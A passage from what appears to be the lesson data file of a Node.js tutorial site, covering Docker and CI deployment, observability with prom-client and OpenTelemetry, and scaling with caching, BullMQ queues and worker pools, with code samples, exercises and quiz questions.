      - run: npm audit --audit-level=high

  image:
    needs: test
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: docker build -t registry.example.com/orders-api:\${{ github.sha }} .
      - run: docker push registry.example.com/orders-api:\${{ github.sha }}
      # then: deploy this exact tag to staging, smoke test, promote to production`,
          lang: 'yaml',
        },
      ],
      gotchas: [
        'Listening on <code>localhost</code> / <code>127.0.0.1</code> inside a container makes the app unreachable from outside the container. Bind to <code>0.0.0.0</code>.',
        '<code>npm ci --omit=dev</code> before the build step removes TypeScript and bundlers; that’s why the build happens in its own stage.',
        'Alpine images use musl: native addons compiled for glibc fail with confusing “symbol not found” or “no such file” errors.',
        'Deploying with a mutable tag like <code>:latest</code> makes rollbacks and “what is running?” questions guesswork. Tag with the git SHA or a version.',
        'PM2 inside Docker duplicates what the orchestrator already does and can hide crashes from it. Use it on VMs, not in containers.',
        'In Lambda, code that runs after you return the response (unawaited promises, timers) may be frozen and run during a later invocation — or never.',
      ],
      tryit: [
        { task: 'Write a <code>.dockerignore</code> and Dockerfile for a plain JavaScript (no build step) Express app, running as non-root with only production dependencies.', sol: `FROM node:24-slim
ENV NODE_ENV=production
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --omit=dev
COPY src ./src
USER node
EXPOSE 3000
CMD ["node", "src/server.js"]`, lang: 'dockerfile' },
        { task: 'Build your image and check its size and the user it runs as.', sol: `docker build -t orders-api:dev .
docker image ls orders-api:dev
docker run --rm orders-api:dev whoami     # node`, lang: 'sh' },
        { task: 'Make <code>server.listen</code> work both locally (port 3000) and on a platform that sets <code>PORT</code>, and log the port it chose.', sol: `const port = Number(process.env.PORT ?? 3000);
server.listen(port, '0.0.0.0', () => console.log(\`listening on \${port}\`));` },
        { task: 'Convert a Lambda handler that creates a new SDK client on every call into one that reuses it across warm invocations.', sol: `import { S3Client, GetObjectCommand } from '@aws-sdk/client-s3';
const s3 = new S3Client({});            // moved out of the handler

export const handler = async (event) => {
  const obj = await s3.send(new GetObjectCommand({ Bucket: process.env.BUCKET, Key: event.key }));
  return { statusCode: 200, body: await obj.Body.transformToString() };
};`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'Why copy <code>package.json</code> and the lockfile <b>before</b> the rest of the source in a Dockerfile?', opts: ['So the npm ci layer is cached and only re-runs when dependencies change', 'npm requires it', 'It makes the image smaller', 'It sets file permissions'], a: 0, why: 'Docker caches layers; source changes then don’t invalidate the slow dependency install.' },
        { q: 'What is the main risk of <code>node:24-alpine</code>?', opts: ['It has no npm', 'It cannot run ES modules', 'It is always slower to start', 'It uses musl libc, so some native addons need special builds'], a: 3, why: 'Alpine uses musl instead of glibc; prebuilt binaries for glibc may not work.' },
        { q: 'In AWS Lambda, where should you create a database or SDK client?', opts: ['Inside the handler, every call', 'Outside the handler, at module scope, so warm invocations reuse it', 'In a setTimeout after the response', 'You cannot use clients in Lambda'], a: 1, why: 'Module scope runs once per instance (cold start) and is reused by later warm invocations.' },
        { q: 'Your container starts fine but the platform says it never became healthy. The app logs “listening on localhost:3000”. Likely cause?', opts: ['Wrong Node version', 'Missing HEALTHCHECK', 'It is bound to loopback inside the container; bind to 0.0.0.0 and use PORT', 'NODE_ENV is wrong'], a: 2, why: 'Loopback inside a container isn’t reachable from the platform’s proxy.' },
        { q: 'What is the best tag to deploy?', opts: [':latest', ':stable', 'An immutable tag such as the git SHA', 'No tag'], a: 2, why: 'Immutable tags tell you exactly what is running and make rollbacks trivial.' },
        { q: 'PM2 is stopping your app after ~1.6 seconds even though your shutdown needs 8. What do you change?', opts: ['Use npm start', 'Raise kill_timeout and handle SIGINT', 'Disable cluster mode', 'Increase max_memory_restart'], a: 1, why: 'PM2 sends SIGINT and waits <code>kill_timeout</code> (short by default) before killing.' },
      ],
      keywords: ['multi-stage build', 'node:slim', 'alpine / musl', 'distroless', '.dockerignore', 'npm ci --omit=dev', 'USER node', 'HEALTHCHECK', 'systemd', 'PM2', 'cold start', 'CI/CD'],
      docs: [
        ['Dockerfile reference', 'https://docs.docker.com/reference/dockerfile/'],
        ['Docker build best practices', 'https://docs.docker.com/build/building/best-practices/'],
        ['Docker Node.js best practices', 'https://github.com/nodejs/docker-node/blob/main/docs/BestPractices.md'],
        ['npm ci', 'https://docs.npmjs.com/cli/v10/commands/npm-ci'],
        ['PM2', 'https://github.com/Unitech/pm2'],
      ],
      related: ['graceful-shutdown', 'config', 'cluster', 'observability', 'scaling'],
    },

    // ───────────────────────────── observability ─────────────────────────────

    {
      id: 'observability',
      stage: 'prod',
      level: 2,
      e: '🔭',
      title: 'Observability: logs, metrics, traces',
      one: 'Make your running service explain itself: structured logs say what happened, metrics say how much and how fast, and traces show where the time went across services.',
      why: 'When p99 latency doubles at 2 a.m., “add a console.log and redeploy” is too slow. With the right signals you can answer in minutes: is it one route or all of them? Is the event loop lagging? Is the slowness in our code, the database, or the payments API? Node has specific failure modes — event loop lag, heap growth — that you must measure explicitly.',
      analogy: { e: '🚗', t: 'Metrics are the dashboard gauges (speed, fuel, temperature). Logs are the trip diary (“14:02 stopped for fuel”). Traces are the GPS route replay showing exactly which roads the journey took and where you sat in traffic. You need all three to explain why you arrived late.' },
      sections: [
        {
          h: 'The three pillars',
          p: '<table class="cmp-table"><tr><th>Signal</th><th>Answers</th><th>Node tools</th><th>Cost</th></tr><tr><td><b>Logs</b></td><td>What happened to <i>this</i> request/job?</td><td>pino, winston → stdout → Loki, ELK, CloudWatch…</td><td>Grows with traffic</td></tr><tr><td><b>Metrics</b></td><td>How many, how fast, how full — over time?</td><td>prom-client, OpenTelemetry metrics → Prometheus, Grafana</td><td>Cheap: numbers, not events</td></tr><tr><td><b>Traces</b></td><td>Where did the time go across services?</td><td>OpenTelemetry → Jaeger, Tempo, Honeycomb, Datadog…</td><td>Usually sampled</td></tr></table><p>The magic is in <b>correlation</b>: a metric alert shows a spike, an exemplar or trace shows the slow request, and the trace ID takes you to its log lines. Put the same <code>traceId</code> on all three.</p><p>Logs in production should be <b>structured JSON</b> on stdout, one event per line, with stable field names (<code>level</code>, <code>msg</code>, <code>reqId</code>, <code>traceId</code>, <code>userId</code>, <code>durationMs</code>). The <b>logging</b> lesson covers pino in depth.</p>',
        },
        {
          h: 'Metrics with prom-client',
          p: '<p><b>prom-client</b> is the standard Prometheus client for Node. <code>collectDefaultMetrics()</code> gives you a lot for free: CPU, resident memory, heap size and usage per V8 space, GC durations, active handles, and <b>event loop lag</b> (<code>nodejs_eventloop_lag_seconds</code> plus percentiles such as <code>nodejs_eventloop_lag_p99_seconds</code>).</p><p>Then add your own: a <b>histogram</b> for request duration (labelled by method, route and status), counters for business events (orders placed, payments failed).</p>',
          code: `// metrics.mjs — npm i prom-client express
import express from 'express';
import client from 'prom-client';

client.collectDefaultMetrics();                 // process + Node runtime metrics

const httpDuration = new client.Histogram({
  name: 'http_request_duration_seconds',
  help: 'HTTP request duration in seconds',
  labelNames: ['method', 'route', 'status_code'],
  buckets: [0.005, 0.01, 0.025, 0.05, 0.1, 0.25, 0.5, 1, 2.5, 5],
});
const ordersPlaced = new client.Counter({ name: 'orders_placed_total', help: 'Orders placed' });

const app = express();

app.use((req, res, next) => {
  const end = httpDuration.startTimer();
  res.on('finish', () => {
    // use the route PATTERN (/orders/:id), never the raw URL (/orders/9f3a...)
    end({ method: req.method, route: req.route?.path ?? 'unmatched', status_code: res.statusCode });
  });
  next();
});

app.post('/orders', (req, res) => { ordersPlaced.inc(); res.status(201).end(); });

app.get('/metrics', async (req, res) => {        // Prometheus scrapes this
  res.set('Content-Type', client.register.contentType);
  res.end(await client.register.metrics());
});

app.listen(3000);`,
          lang: 'mjs',
          tip: 'Every unique label combination is a separate time series. Labels like user ID, order ID or raw URL create “cardinality explosions” that can take down your metrics backend. Keep labels to small, fixed sets.',
        },
        {
          h: 'What to measure: RED and USE',
          p: '<p>Two checklists stop you from drowning in graphs:</p><ul><li><b>RED</b> — for every service and endpoint (what users feel): <b>R</b>ate (requests/s), <b>E</b>rrors (failed requests/s), <b>D</b>uration (latency distribution: p50, p95, p99).</li><li><b>USE</b> — for every resource (why it happens): <b>U</b>tilisation (CPU %, pool in use), <b>S</b>aturation (event loop lag, queue depth, requests waiting for a DB connection), <b>E</b>rrors (timeouts, OOM kills).</li></ul><p>Histograms let Prometheus compute percentiles across all instances. Averages hide the slow tail — always look at p95/p99.</p>',
          code: `# Rate: requests per second per route
sum by (route) (rate(http_request_duration_seconds_count[5m]))

# Errors: share of 5xx responses
sum(rate(http_request_duration_seconds_count{status_code=~"5.."}[5m]))
  / sum(rate(http_request_duration_seconds_count[5m]))

# Duration: p99 latency per route, across all instances
histogram_quantile(0.99, sum by (le, route) (rate(http_request_duration_seconds_bucket[5m])))

# Saturation: worst event loop lag across instances
max(nodejs_eventloop_lag_p99_seconds)`,
          lang: 'text',
        },
        {
          h: 'Event loop lag and utilisation, by hand',
          p: '<p>Event loop lag — how late timers fire — is the single most Node-specific health signal. If it climbs, <b>every</b> request on that process is slowed, whatever the route. Node measures it natively with <code>perf_hooks.monitorEventLoopDelay()</code> (values in <b>nanoseconds</b>). <code>performance.eventLoopUtilization()</code> tells you what fraction of time the loop was busy — a better “CPU saturation” signal for Node than OS CPU %.</p>',
          code: `// loop-health.mjs — report event loop delay + utilisation every 10 s
import { monitorEventLoopDelay, performance } from 'node:perf_hooks';

const delay = monitorEventLoopDelay({ resolution: 20 });
delay.enable();
let lastElu = performance.eventLoopUtilization();

setInterval(() => {
  const elu = performance.eventLoopUtilization(lastElu); // delta since last report
  lastElu = performance.eventLoopUtilization();
  console.log(JSON.stringify({
    msg: 'loop health',
    lagP50Ms: +(delay.percentile(50) / 1e6).toFixed(1),
    lagP99Ms: +(delay.percentile(99) / 1e6).toFixed(1),
    lagMaxMs: +(delay.max / 1e6).toFixed(1),
    utilization: +elu.utilization.toFixed(2),  // 0..1, near 1 = saturated
  }));
  delay.reset();
}, 10_000).unref();`,
          lang: 'mjs',
        },
        {
          h: 'Traces with OpenTelemetry',
          p: '<p><b>OpenTelemetry</b> (OTel) is the vendor-neutral standard for traces, metrics and logs. Its Node <b>auto-instrumentations</b> patch popular modules — <code>http</code>, <code>fetch</code>/undici, Express, Fastify, pg, mysql2, ioredis, mongodb, gRPC and more — so you get a span for every inbound request, DB query and outbound call without touching your code.</p><p>The instrumentation must load <b>before</b> your app imports those modules, so start Node with <code>--import ./instrumentation.mjs</code> (or <code>--require</code> for CommonJS). For ESM apps, check the OTel JS docs for the extra loader-hook step — that part has been changing between releases.</p>',
          code: `// instrumentation.mjs
// npm i @opentelemetry/sdk-node @opentelemetry/auto-instrumentations-node \\
//       @opentelemetry/exporter-trace-otlp-http
import { NodeSDK } from '@opentelemetry/sdk-node';
import { getNodeAutoInstrumentations } from '@opentelemetry/auto-instrumentations-node';
import { OTLPTraceExporter } from '@opentelemetry/exporter-trace-otlp-http';

const sdk = new NodeSDK({
  serviceName: 'orders-api',
  traceExporter: new OTLPTraceExporter(),   // sends to OTEL_EXPORTER_OTLP_ENDPOINT (default localhost:4318)
  instrumentations: [getNodeAutoInstrumentations({
    '@opentelemetry/instrumentation-fs': { enabled: false },  // very noisy
  })],
});
sdk.start();

process.on('SIGTERM', () => { sdk.shutdown().catch(console.error); }); // flush spans on exit

// start the app with:
//   node --import ./instrumentation.mjs dist/server.js
//
// or zero-code, configured purely by env vars:
//   OTEL_SERVICE_NAME=orders-api OTEL_TRACES_EXPORTER=otlp \\
//   node --require @opentelemetry/auto-instrumentations-node/register dist/server.js`,
          lang: 'mjs',
          tip: 'Send telemetry to an <b>OpenTelemetry Collector</b> (a sidecar or agent) rather than straight to a vendor. The collector batches, samples, scrubs secrets and can fan out to several backends; switching vendors becomes a config change.',
        },
        {
          h: 'Trace context propagation',
          p: '<p>A trace spans services because every outgoing call carries a <b>W3C <code>traceparent</code></b> header: <code>00-&lt;32-hex trace id&gt;-&lt;16-hex parent span id&gt;-&lt;flags&gt;</code>. The next service reads it and continues the same trace. Inside one process, Node’s <code>AsyncLocalStorage</code> keeps “the current trace” attached to the request across every <code>await</code>, callback and timer.</p><p>OpenTelemetry does all this automatically. Here is the mechanism in miniature:</p>',
          code: `// trace.mjs — inbound header -> AsyncLocalStorage -> logs + outbound header
import http from 'node:http';
import { AsyncLocalStorage } from 'node:async_hooks';
import { randomBytes } from 'node:crypto';

const als = new AsyncLocalStorage();
const log = (msg) => console.log(JSON.stringify({ traceId: als.getStore()?.traceId, msg }));

// W3C traceparent: version-traceId(32 hex)-parentSpanId(16 hex)-flags
function readTraceId(header) {
  const m = /^00-([0-9a-f]{32})-[0-9a-f]{16}-[0-9a-f]{2}$/.exec(header ?? '');
  return m ? m[1] : randomBytes(16).toString('hex'); // no header? start a new trace
}

// "inventory" service: just logs what trace it was called with
const inventory = http.createServer((req, res) => {
  als.run({ traceId: readTraceId(req.headers.traceparent) }, () => {
    log('inventory: reserve stock');
    res.end('ok');
  });
});

// "orders" service: calls inventory, forwarding the same traceId with a new span id
const orders = http.createServer((req, res) => {
  als.run({ traceId: readTraceId(req.headers.traceparent) }, async () => {
    log('orders: received request');
    const { traceId } = als.getStore();
    const traceparent = \`00-\${traceId}-\${randomBytes(8).toString('hex')}-01\`;
    await fetch(\`http://localhost:\${inventory.address().port}/reserve\`, { headers: { traceparent } });
    log('orders: done');                // still the same traceId after the await
    res.end('created');
  });
});

inventory.listen(0);
orders.listen(0, async () => {
  const incoming = '00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01'; // from the gateway
  await fetch(\`http://localhost:\${orders.address().port}/orders\`, { headers: { traceparent: incoming } });
  orders.close(); inventory.close();
});`,
          lang: 'mjs',
          out: `{"traceId":"4bf92f3577b34da6a3ce929d0e0e4736","msg":"orders: received request"}
{"traceId":"4bf92f3577b34da6a3ce929d0e0e4736","msg":"inventory: reserve stock"}
{"traceId":"4bf92f3577b34da6a3ce929d0e0e4736","msg":"orders: done"}`,
        },
        {
          h: 'Alerting on what matters',
          p: '<p>Page a human only for <b>symptoms users feel</b> (error rate, latency, availability — ideally as SLO burn rates). Send <b>causes</b> (CPU, lag, heap) to a dashboard or a lower-urgency channel, unless they reliably predict an outage. Node-specific alerts worth having:</p><ul><li><b>Event loop lag</b> p99 above ~100 ms for several minutes: something is blocking (sync code, huge JSON, CPU work).</li><li><b>Heap usage</b> close to the heap limit, or steadily rising across GCs over hours: a likely memory leak, heading for an OOM crash.</li><li><b>Restarts / OOM kills</b> of containers.</li><li><b>Saturation</b>: DB pool waiting count, queue depth and job age.</li></ul>',
          code: `# prometheus alert rules (excerpt)
groups:
  - name: orders-api
    rules:
      - alert: HighErrorRate
        expr: |
          sum(rate(http_request_duration_seconds_count{status_code=~"5.."}[5m]))
            / sum(rate(http_request_duration_seconds_count[5m])) > 0.02
        for: 5m
        labels: { severity: page }
      - alert: EventLoopLagHigh
        expr: max by (instance) (nodejs_eventloop_lag_p99_seconds) > 0.1
        for: 5m
        labels: { severity: ticket }
      - alert: HeapNearLimit
        expr: |
          sum by (instance) (nodejs_heap_space_size_used_bytes)
            / sum by (instance) (nodejs_heap_space_size_total_bytes) > 0.9
        for: 15m
        labels: { severity: ticket }`,
          lang: 'yaml',
          tip: 'Prometheus names and exact metric sets depend on the prom-client version; check <code>/metrics</code> on your own service before copying alert expressions.',
        },
        {
          h: 'diagnostics_channel: built-in hooks for tools',
          p: '<p><code>node:diagnostics_channel</code> is a tiny publish/subscribe API inside the process. Node core publishes events on named channels (HTTP server and client requests, undici/<code>fetch</code>, net, workers…), and libraries can publish their own. APM tools and OpenTelemetry instrumentations increasingly use it instead of monkey-patching modules. Publishing is almost free when nobody subscribes.</p>',
          code: `// dc.mjs — watch every HTTP request without touching the handler code
import diagnostics_channel from 'node:diagnostics_channel';
import http from 'node:http';

// Built-in channels published by node:http
diagnostics_channel.subscribe('http.server.request.start', ({ request }) => {
  console.log('[dc] request start', request.method, request.url);
});
diagnostics_channel.subscribe('http.server.response.finish', ({ request, response }) => {
  console.log('[dc] response finish', request.url, response.statusCode);
});

// Your own library can publish too
const ch = diagnostics_channel.channel('shop:order.created');
ch.subscribe((msg) => console.log('[dc] order created', msg.id));

const server = http.createServer((req, res) => {
  if (ch.hasSubscribers) ch.publish({ id: 'ord_42' }); // ~free when nobody listens
  res.writeHead(201).end();
});

server.listen(0, async () => {
  const { port } = server.address();
  await fetch(\`http://localhost:\${port}/orders\`, { method: 'POST' });
  server.close();
});`,
          lang: 'mjs',
          out: `[dc] request start POST /orders
[dc] order created ord_42
[dc] response finish /orders 201`,
        },
      ],
      gotchas: [
        'Using <code>req.url</code> as a metric label creates a new time series per ID. Use the route pattern.',
        'OTel instrumentation loaded <b>after</b> <code>import express</code> silently instruments nothing. It must run first, via <code>--import</code>/<code>--require</code>.',
        'Averages lie: a 50 ms average can hide a 4-second p99 that is losing you customers. Use histograms and percentiles.',
        'Logs written with <code>console.log</code> of multi-line objects break into many lines in most log platforms. Emit one JSON object per line.',
        'High event loop lag makes <i>everything</i> look slow — including DB spans in traces, because the callbacks run late. Check lag before blaming the database.',
        'Forgetting to flush/shutdown the OTel SDK on SIGTERM loses the spans from the last seconds — often the most interesting ones.',
      ],
      tryit: [
        { task: 'Add a <code>/metrics</code> endpoint to a plain <code>node:http</code> server with prom-client’s default metrics, then find the event loop lag metric in its output.', sol: `import http from 'node:http';
import client from 'prom-client';
client.collectDefaultMetrics();

http.createServer(async (req, res) => {
  if (req.url === '/metrics') {
    res.setHeader('Content-Type', client.register.contentType);
    return res.end(await client.register.metrics());
  }
  res.end('ok');
}).listen(3000);
// curl -s localhost:3000/metrics | grep eventloop_lag`, lang: 'mjs' },
        { task: 'Block the event loop for 500 ms every 2 seconds (a busy <code>while</code> loop) and watch <code>loop-health.mjs</code> report it.', sol: `setInterval(() => {
  const end = Date.now() + 500;
  while (Date.now() < end) {}   // simulate sync CPU work
}, 2_000);
// lagMaxMs in the report should jump to roughly 500` },
        { task: 'Extend the <code>trace.mjs</code> idea: write a <code>log()</code> helper that automatically adds <code>reqId</code> from AsyncLocalStorage, and an Express middleware that sets it.', sol: `import { AsyncLocalStorage } from 'node:async_hooks';
import { randomUUID } from 'node:crypto';

const als = new AsyncLocalStorage();
export const log = (msg, extra = {}) =>
  console.log(JSON.stringify({ reqId: als.getStore()?.reqId, msg, ...extra }));

export function requestContext(req, res, next) {
  const reqId = req.get('x-request-id') ?? randomUUID();
  res.set('x-request-id', reqId);
  als.run({ reqId }, next);
}`, lang: 'mjs' },
        { task: 'Write the PromQL for the p95 latency of only the <code>POST /orders</code> route.', sol: `histogram_quantile(0.95,
  sum by (le) (rate(http_request_duration_seconds_bucket{method="POST", route="/orders"}[5m])))`, lang: 'text' },
      ],
      quiz: [
        { q: 'Which signal is best for answering “why was <i>this one</i> request slow across three services?”', opts: ['A trace', 'Metrics', 'CPU graphs', 'npm audit'], a: 0, why: 'A distributed trace shows each hop and span with timings for a single request.' },
        { q: 'Why record request duration as a <b>histogram</b>?', opts: ['Histograms use less disk than counters', 'Prometheus can’t store gauges', 'To group by user ID', 'So you can compute percentiles (p95/p99) across instances'], a: 3, why: 'Bucketed histograms can be aggregated across instances and turned into quantiles with histogram_quantile.' },
        { q: 'Why must the OpenTelemetry setup run via <code>--import</code>/<code>--require</code> before your app?', opts: ['It needs root', 'It patches modules like http and pg when they are loaded, so it must be in place first', 'It compiles TypeScript', 'It sets NODE_ENV'], a: 1, why: 'Auto-instrumentation hooks module loading; modules imported earlier won’t be instrumented.' },
        { q: 'What does the USE method look at?', opts: ['Users, Sessions, Events', 'Uptime, Speed, Efficiency', 'Utilisation, Saturation, Errors of resources', 'Unit, System, End-to-end tests'], a: 2, why: 'USE (Brendan Gregg) checks each resource; RED (Rate, Errors, Duration) checks each service.' },
        { q: 'Which is the most Node-specific saturation metric?', opts: ['Disk IOPS', 'Event loop lag / utilisation', 'Number of npm packages', 'TLS version'], a: 1, why: 'A single-threaded loop that is busy or blocked delays every request on the process.' },
        { q: 'What carries trace context between services over HTTP?', opts: ['The W3C traceparent header', 'A cookie named trace', 'The User-Agent header', 'Nothing; the backend guesses'], a: 0, why: 'traceparent holds the trace ID, parent span ID and flags, so the next service continues the trace.' },
      ],
      keywords: ['logs', 'metrics', 'traces', 'prom-client', 'histogram', 'cardinality', 'RED', 'USE', 'event loop lag', 'OpenTelemetry', 'traceparent', 'diagnostics_channel'],
      docs: [
        ['perf_hooks: monitorEventLoopDelay', 'https://nodejs.org/api/perf_hooks.html#perf_hooksmonitoreventloopdelayoptions'],
        ['diagnostics_channel', 'https://nodejs.org/api/diagnostics_channel.html'],
        ['AsyncLocalStorage', 'https://nodejs.org/api/async_context.html'],
        ['OpenTelemetry: Node.js getting started', 'https://opentelemetry.io/docs/languages/js/getting-started/nodejs/'],
        ['prom-client', 'https://github.com/siimon/prom-client'],
      ],
      related: ['logging', 'perf-tuning', 'blocking-loop', 'profiling', 'graceful-shutdown'],
    },

    // ───────────────────────────── scaling ─────────────────────────────

    {
      id: 'scaling',
      stage: 'prod',
      level: 3,
      e: '📈',
      title: 'Scaling Node services',
      one: 'Scale Node by running many small stateless processes behind a load balancer, keeping shared state in Redis and the database, moving slow work to queues, and protecting every shared resource from the crowd.',
      why: 'One Node process uses one CPU core for your JavaScript. Past that you must run more processes — and the moment you have two, in-memory sessions, caches, rate limiters and cron jobs start to behave wrongly. Scale-out also multiplies database connections and turns a cache miss into a thundering herd. These are the problems that bite at 10× traffic.',
      analogy: { e: '🏪', t: 'Scaling a shop: a bigger single till (vertical) only goes so far, so you add more tills (horizontal). That only works if every cashier can serve any customer — prices and stock must be in a shared system, not in one cashier’s head (stateless). Deliveries go to the back room (queues) so the tills keep moving.' },
      sections: [
        {
          h: 'Vertical vs horizontal',
          p: '<ul><li><b>Vertical</b> (bigger machine): easy, no code changes — but a Node process only runs your JavaScript on one core, so more cores help only if you run more processes (<code>cluster</code>, PM2, multiple containers) or worker threads. There is also a ceiling and a single point of failure.</li><li><b>Horizontal</b> (more instances): the standard way. Containers with 1 vCPU (or slightly less) each, scaled by an autoscaler on CPU, event loop utilisation or request rate. Requires stateless processes.</li></ul><p>Before scaling out, check whether one process is wasting its core: blocking sync calls, N+1 queries, no caching. Fixing a hot path is cheaper than 10 more pods. Then scale for <b>resilience</b> too: at least 2–3 replicas, so a crash or a deploy is invisible.</p>',
        },
        {
          h: 'Stateless processes',
          p: '<p>Any instance must be able to handle any request, and any instance may die at any time. Move state out of process memory:</p><table class="cmp-table"><tr><th>In-process state</th><th>Breaks because</th><th>Move it to</th></tr><tr><td>Sessions in memory</td><td>Next request hits another instance → logged out</td><td>Redis session store, or signed stateless tokens</td></tr><tr><td>Uploaded files on local disk</td><td>Other instances can’t see them; disk vanishes on redeploy</td><td>Object storage (S3, GCS, Azure Blob)</td></tr><tr><td><code>setInterval</code> cron jobs</td><td>Run N times, once per instance</td><td>A scheduler (Kubernetes CronJob, BullMQ repeatable jobs) or a leader lock</td></tr><tr><td>In-memory rate limits, counters</td><td>Each instance counts separately</td><td>Redis</td></tr><tr><td>WebSocket rooms</td><td>Users in one room are on different instances</td><td>A pub/sub adapter (Redis, NATS) to broadcast between instances</td></tr></table><p>In-memory <b>caches</b> are fine as long as they are only a speed-up and stale data is acceptable for the TTL.</p>',
        },
        {
          h: 'Caching layers: in-memory LRU vs Redis',
          p: '<table class="cmp-table"><tr><th></th><th>In-process (Map / LRU)</th><th>Redis (shared)</th></tr><tr><td>Latency</td><td>Nanoseconds</td><td>~0.2–1 ms network round trip</td></tr><tr><td>Shared between instances</td><td>No — each has its own copy</td><td>Yes</td></tr><tr><td>Invalidation</td><td>Hard: must notify every instance</td><td>One delete</td></tr><tr><td>Survives restarts</td><td>No</td><td>Yes (if persisted)</td></tr><tr><td>Memory</td><td>Counts against your heap</td><td>Separate server</td></tr></table><p>Many systems use <b>both</b>: a tiny in-process LRU with a short TTL (seconds) for very hot keys, in front of Redis, in front of the database. An in-memory cache <b>must be bounded</b> — an unbounded <code>Map</code> is the number-one Node memory leak. In production use a proven package such as <code>lru-cache</code>; the idea is this small:</p>',
          code: `// lru.mjs — a tiny LRU cache: a Map remembers insertion order
class LRU {
  constructor(max) { this.max = max; this.map = new Map(); }
  get(key) {
    if (!this.map.has(key)) return undefined;
    const value = this.map.get(key);
    this.map.delete(key);            // move to the "most recent" end
    this.map.set(key, value);
    return value;
  }
  set(key, value) {
    this.map.delete(key);
    this.map.set(key, value);
    if (this.map.size > this.max) {
      this.map.delete(this.map.keys().next().value); // evict the least recently used
    }
  }
}

const sessions = new LRU(2);
sessions.set('alice', 1);
sessions.set('bob', 2);
sessions.get('alice');               // alice is now most recent
sessions.set('carol', 3);            // evicts bob
console.log([...sessions.map.keys()]);`,
          lang: 'mjs',
          out: `[ 'alice', 'carol' ]`,
        },
        {
          h: 'Cache-aside, TTLs and stampede protection',
          p: '<p><b>Cache-aside</b> is the most common pattern: read the cache; on a miss, load from the database and store the result with a <b>TTL</b>. On writes, update the database and <b>delete</b> the cache key (don’t try to update both — that races).</p><p>The danger is the <b>stampede</b> (thundering herd): a hot key expires, and 500 concurrent requests all miss and all hit the database at once. Defences: share the in-flight promise inside a process (below), a short Redis lock (<code>SET key value NX PX 5000</code>) across processes, refreshing hot keys early, and adding <b>random jitter</b> to TTLs so keys don’t all expire in the same second.</p>',
          code: `// cache.mjs — cache-aside with TTL + stampede protection (single process)
import { setTimeout as sleep } from 'node:timers/promises';

let dbCalls = 0;
async function loadProductFromDb(id) {   // pretend this is a slow SQL query
  dbCalls++;
  await sleep(100);
  return { id, name: 'Coffee grinder', price: 89 };
}

const cache = new Map();     // key -> { value, expiresAt }   (use a bounded LRU in real code)
const inflight = new Map();  // key -> Promise (requests currently hitting the DB)

async function getProduct(id, ttlMs = 30_000) {
  const key = \`product:\${id}\`;
  const hit = cache.get(key);
  if (hit && hit.expiresAt > Date.now()) return hit.value;      // 1. cache hit

  if (inflight.has(key)) return inflight.get(key);               // 2. someone is already loading it

  const p = loadProductFromDb(id)                                // 3. miss: load once...
    .then((value) => {
      cache.set(key, { value, expiresAt: Date.now() + ttlMs });  // ...store with a TTL
      return value;
    })
    .finally(() => inflight.delete(key));
  inflight.set(key, p);
  return p;
}

// 100 concurrent requests for the same hot product right after a deploy (cold cache)
const results = await Promise.all(Array.from({ length: 100 }, () => getProduct(7)));
console.log('responses:', results.length, 'db calls:', dbCalls);

await getProduct(7);
console.log('after warm-up, db calls still:', dbCalls);`,
          lang: 'mjs',
          out: `responses: 100 db calls: 1
after warm-up, db calls still: 1`,
          tip: 'The same function against Redis: <code>const cached = await redis.get(key)</code>; on a miss, load and <code>await redis.set(key, JSON.stringify(value), \'EX\', 300 + Math.floor(Math.random() * 30))</code>. The in-flight map still helps inside each process.',
        },
        {
          h: 'Background jobs with BullMQ',
          p: '<p>Anything that doesn’t need to finish before the response — sending email, generating PDFs, resizing images, calling slow partner APIs — belongs in a <b>queue</b>. The request enqueues a job and returns <code>202 Accepted</code>; separate <b>worker</b> processes do the work and can be scaled independently.</p><p><b>BullMQ</b> (on Redis) is the common choice in Node. Rules that keep queues sane:</p><ul><li><b>Retries with backoff</b>: networks fail; retry with exponential delays, then park the job as failed for inspection.</li><li><b>Idempotent jobs</b>: delivery is at-least-once, so a job may run twice (a worker crashes after sending the email but before acknowledging). Use a deterministic <code>jobId</code> to avoid duplicates and make handlers safe to repeat (check “already sent?” first).</li><li><b>Small payloads</b>: pass IDs, not whole objects; load fresh data in the worker.</li><li>Monitor <b>queue depth and job age</b> — the queue’s saturation signal.</li></ul>',
          code: `// queue.mjs — npm i bullmq
import { Queue, Worker } from 'bullmq';

const connection = { host: process.env.REDIS_HOST ?? 'localhost', port: 6379 };
export const emailQueue = new Queue('emails', { connection });

// In the API: enqueue and return immediately
export async function onUserSignedUp(userId) {
  await emailQueue.add('welcome', { userId }, {
    jobId: \`welcome-\${userId}\`,                     // same user => same job, no duplicates
    attempts: 5,
    backoff: { type: 'exponential', delay: 2_000 },  // 2 s, 4 s, 8 s, ...
    removeOnComplete: 1_000,                          // keep Redis tidy
    removeOnFail: 5_000,
  });
}

// In a separate worker process (scale these independently)
const worker = new Worker('emails', async (job) => {
  const user = await db.users.find(job.data.userId);
  if (user.welcomeEmailSentAt) return 'already sent';   // idempotent: safe to re-run
  await mailer.send(user.email, 'Welcome!');
  await db.users.markWelcomeSent(user.id);
}, { connection, concurrency: 10 });

worker.on('failed', (job, err) => console.error(\`job \${job?.id} failed: \${err.message}\`));
// on SIGTERM: await worker.close();  // finishes active jobs, takes no new ones`,
          lang: 'mjs',
        },
        {
          h: 'Offloading CPU work',
          p: '<p>CPU-heavy work (image processing, PDF rendering, big JSON transforms, bcrypt with high cost, compression) blocks the event loop for every request on that process. Options, from simplest:</p><ol><li><b>Make it async in the library</b>: <code>crypto.scrypt</code>, <code>zlib.gzip</code> and <code>sharp</code> already run on background threads. Use their async APIs, never the <code>*Sync</code> ones in a server.</li><li><b>Worker threads</b> with a pool (<b>piscina</b>) for your own JavaScript CPU work — same process, no network hop.</li><li><b>A queue + dedicated worker service</b> for anything slow enough that the user shouldn’t wait (seconds or more).</li><li><b>A different language or service</b> for heavy number crunching (Rust/Go service, WASM, a managed API).</li></ol>',
          code: `// report-pool.mjs — npm i piscina
import { Piscina } from 'piscina';

// ./report-worker.mjs exports: export default ({ orders }) => buildCsv(orders);
const pool = new Piscina({
  filename: new URL('./report-worker.mjs', import.meta.url).href,
  maxThreads: 4,                       // roughly the number of cores you can spare
});

app.get('/reports/monthly', async (req, res) => {
  const orders = await db.orders.forMonth(req.query.month);
  const csv = await pool.run({ orders });   // CPU work happens off the event loop
